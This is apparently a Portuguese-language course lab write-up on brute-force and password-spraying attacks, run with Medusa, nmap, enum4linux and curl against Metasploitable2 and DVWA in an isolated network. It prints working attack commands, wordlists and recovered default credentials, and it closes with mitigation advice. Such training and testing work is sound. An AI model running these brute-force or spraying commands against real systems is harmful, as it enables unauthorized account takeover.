# Desafio: Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático desenvolvido para o desafio de código da trilha de Segurança da Informação (DIO), com o objetivo de simular ataques de força bruta e password spraying em ambiente controlado, utilizando o Kali Linux, o Medusa e a máquina vulnerável Metasploitable2.

> ⚠️ **Aviso:** todos os testes foram realizados exclusivamente em um laboratório isolado (rede host-only, sem acesso à internet), contra uma máquina criada propositalmente para fins educacionais (Metasploitable2). Nenhuma técnica aqui descrita deve ser aplicada contra sistemas reais sem autorização explícita.

## Sumário

- [Ambiente de testes](#ambiente-de-testes)
- [1. Reconhecimento (Nmap)](#1-reconhecimento-nmap)
- [2. Força bruta em FTP](#2-força-bruta-em-ftp)
- [3. Brute force em formulário web (DVWA)](#3-brute-force-em-formulário-web-dvwa)
- [4. Enumeração e Password Spraying em SMB](#4-enumeração-e-password-spraying-em-smb)
- [Wordlists utilizadas](#wordlists-utilizadas)
- [Recomendações de mitigação](#recomendações-de-mitigação)
- [Aprendizados](#aprendizados)

---

## Ambiente de testes

| Item | Detalhe |
|---|---|
| Máquina atacante | Kali Linux (VirtualBox) |
| Máquina alvo | Metasploitable2 (VirtualBox) |
| Rede | Host-only (`192.168.56.0/24`), isolada da internet |
| IP do Kali | atribuído via DHCP da rede host-only |
| IP do alvo | `192.168.56.103` |

A rede foi configurada como **Host-only** (e não Bridge ou NAT) justamente para garantir que as tentativas de força bruta ficassem contidas entre as duas VMs, sem qualquer risco de atingir redes externas.

---

## 1. Reconhecimento (Nmap)

Antes de qualquer ataque, foi feito um escaneamento de portas para identificar os serviços ativos no alvo:

```bash
nmap -sV -p 21,22,80,139,445 192.168.56.103
```

**Resultado:**
```
PORT    STATE SERVICE      VERSION
21/tcp  open  ftp          vsftpd 2.3.4
22/tcp  open  ssh          OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http         Apache httpd 2.2.8 (Ubuntu)
139/tcp open  netbios-ssn  Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn  Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

Com base nisso, foram definidos os três alvos do desafio: **FTP (21)**, **HTTP/DVWA (80)** e **SMB (139/445)**.

> 📌 Observação: a versão do serviço FTP (`vsftpd 2.3.4`) é conhecida por possuir uma vulnerabilidade histórica de backdoor — só pela informação de versão já é possível priorizar esse serviço como alvo de maior risco.

![Resultado do Nmap](images/nmap-scan.png)

---

## 2. Força bruta em FTP

**Ferramenta:** Medusa, módulo `ftp` (protocolo padronizado, com códigos de resposta nativos — não exige configuração extra de sucesso/falha).

```bash
medusa -h 192.168.56.103 -U users.txt -P pass.txt -M ftp
```

**Resultado:**
```
ACCOUNT FOUND: [ftp] Host: 192.168.56.103 User: msfadmin Password: msfadmin [SUCCESS]
```

**Validação manual** (login real, confirmando que a credencial encontrada funciona de fato):
```bash
ftp 192.168.56.103
# Name: msfadmin
# Password: msfadmin
# 230 Login successful.
```

![Ataque de força bruta em FTP com Medusa](images/medusa-ftp.png)
![Validação manual do login FTP](images/ftp-login-validado.png)

---

## 3. Brute force em formulário web (DVWA)

A Metasploitable2 já inclui o DVWA instalado (`http://192.168.56.103/dvwa/`). O nível de segurança foi configurado como **"low"** antes dos testes.

### Tentativa de automação

```bash
medusa -h 192.168.56.103 -U users.txt -P pass.txt -M web-form \
  -m FORM:'/dvwa/login.php' \
  -m FORM-DATA:'post?username=&password=&Login=Login' \
  -m DENY-SIGNAL:'Login failed'
```

**Problema encontrado:** todas as tentativas retornavam erro:
```
ERROR: The answer was NOT successfully received, understood, and accepted ... error code 302
```

### Investigação do problema

1. Testei a requisição manualmente com `curl -i`, isolando o Medusa da equação, e confirmei que o servidor **sempre** responde com `302 Found` no POST de login — um padrão conhecido como **Post/Redirect/Get (PRG)**:
   - Credencial errada → `Location: login.php` (mensagem "Login failed" só aparece na página seguinte, após o redirecionamento)
   - Credencial correta (`admin`/`password`) → `Location: index.php`, com a mensagem `"You have logged in as 'admin'"`

2. Tentei contornar o problema configurando manualmente o cookie de sessão (`PHPSESSID` + `security=low`) via `CUSTOM-HEADER`, e também ajustando o `DENY-SIGNAL` para buscar o texto do cabeçalho `Location` em vez do corpo da resposta — sem sucesso em ambos os casos.

3. **Conclusão técnica:** o módulo `web-form` do Medusa v2.3 não processa corretamente respostas HTTP `3xx` — ele interrompe a tentativa com erro assim que recebe qualquer status diferente de `200 OK`, antes mesmo de avaliar a condição de sucesso/falha definida. Essa é uma limitação da ferramenta para aplicações com esse padrão de resposta (PRG), não um erro de configuração do ataque.

### Validação manual (sem o Medusa)

```bash
curl -i -L -b cookies.txt -d "username=admin&password=password&Login=Login" \
  http://192.168.56.103/dvwa/login.php
```

**Resultado:** redirecionamento para `index.php`, com a mensagem `"You have logged in as 'admin'"` — confirmando que a credencial padrão (`admin`/`password`) é válida.

![Tela de login do DVWA](images/dvwa-login.png)
![Inspeção do formulário de login (DevTools)](images/dvwa-form-inspect.png)
![Erro 302 no Medusa](images/medusa-dvwa-erro302.png)

---

## 4. Enumeração e Password Spraying em SMB

### Enumeração de usuários (sessão anônima)

```bash
enum4linux -U 192.168.56.103
```

**Achado relevante:**
```
[+] Server 192.168.56.103 allows sessions using username '', password ''
```

O servidor SMB permite **sessão nula (null session)** — ou seja, foi possível listar todas as contas do sistema (`msfadmin`, `user`, `root`, `postgres`, `service`, `www-data`, entre outras) **sem nenhuma autenticação**. Essa é uma vulnerabilidade de configuração por si só.

![Enumeração de usuários via enum4linux](images/enum4linux-smb-users.png)

### Password Spraying

Com base nos usuários reais enumerados, foi montada uma lista reduzida de senhas comuns/padrão, testando poucas senhas contra vários usuários (diferente do brute force tradicional, que testa muitas senhas contra um único usuário):

```bash
medusa -h 192.168.56.103 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

**Resultado:**
```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.103 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
ACCOUNT FOUND: [smbnt] Host: 192.168.56.103 User: user     Password: user     [SUCCESS (ADMIN$ - Access Allowed)]
```

As demais contas testadas (`root`, `postgres`, `service`, `www-data`) não tiveram sucesso com as senhas da lista — comportamento esperado de um password spraying real.

**Validação manual:**
```bash
smbclient -L //192.168.56.103 -U msfadmin
# Password: msfadmin
# → lista de compartilhamentos (shares) retornada com sucesso
```

![Password spraying via SMB com Medusa](images/medusa-smb-spray.png)
![Validação manual via smbclient](images/smbclient-validacao.png)

---

## Wordlists utilizadas

| Arquivo | Conteúdo |
|---|---|
| `users.txt` | `user`, `msfadmin`, `admin`, `root` |
| `pass.txt` | `123456`, `passaword`, `qwerty`, `msfadmin` |
| `smb_users.txt` | `msfadmin`, `user`, `root`, `postgres`, `service`, `www-data` (baseado na enumeração real via `enum4linux`) |
| `senhas_spray.txt` | `msfadmin`, `user`, `postgres`, `service`, `password`, `123456` |

As listas foram mantidas pequenas de propósito, para fins didáticos — em um teste de segurança real, seriam usadas wordlists maiores (ex: `rockyou.txt`, já incluída no Kali).

---

## Recomendações de mitigação

- **Trocar credenciais padrão** de todos os serviços antes de colocar qualquer sistema em produção.
- **Desabilitar FTP não criptografado**, substituindo por SFTP ou FTPS (o FTP tradicional transmite usuário e senha em texto plano, vulnerável a captura por sniffing).
- **Desabilitar sessões SMB anônimas (null sessions)**, evitando enumeração de usuários sem autenticação.
- **Implementar bloqueio de conta** após um número limitado de tentativas de login falhas, em todos os serviços (FTP, SMB e formulários web).
- **Adicionar autenticação multifator (MFA)** sempre que possível, especialmente em serviços administrativos.
- **Monitorar e alertar** sobre múltiplas tentativas de autenticação falhas em curto intervalo de tempo (possível indicativo de brute force/spraying em andamento).

---

## Aprendizados

- Diferença prática entre **força bruta tradicional** (muitas senhas, um usuário) e **password spraying** (poucas senhas, muitos usuários) — e por que o spraying é mais difícil de detectar por políticas de bloqueio de conta.
- Por que serviços que transmitem credenciais em texto plano (como o FTP) são vulneráveis à captura passiva de tráfego (sniffing), independentemente da força da senha.
- Como diagnosticar, isolando a ferramenta de automação (`curl` manual) quando um ataque automatizado falha, em vez de assumir que a credencial está incorreta.
- Identificação de uma limitação real do Medusa (módulo `web-form`) com aplicações que usam o padrão Post/Redirect/Get — e a importância de validar resultados automatizados manualmente, já que até o material de referência do curso apresentava o mesmo problema sem que fosse percebido (falso-positivo generalizado).

---

## Ferramentas utilizadas

- [Kali Linux](https://www.kali.org/)
- [Medusa](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap](https://nmap.org/book/)
- [enum4linux](https://www.kali.org/tools/enum4linux/)
- [DVWA](http://www.dvwa.co.uk/)
- Metasploitable2
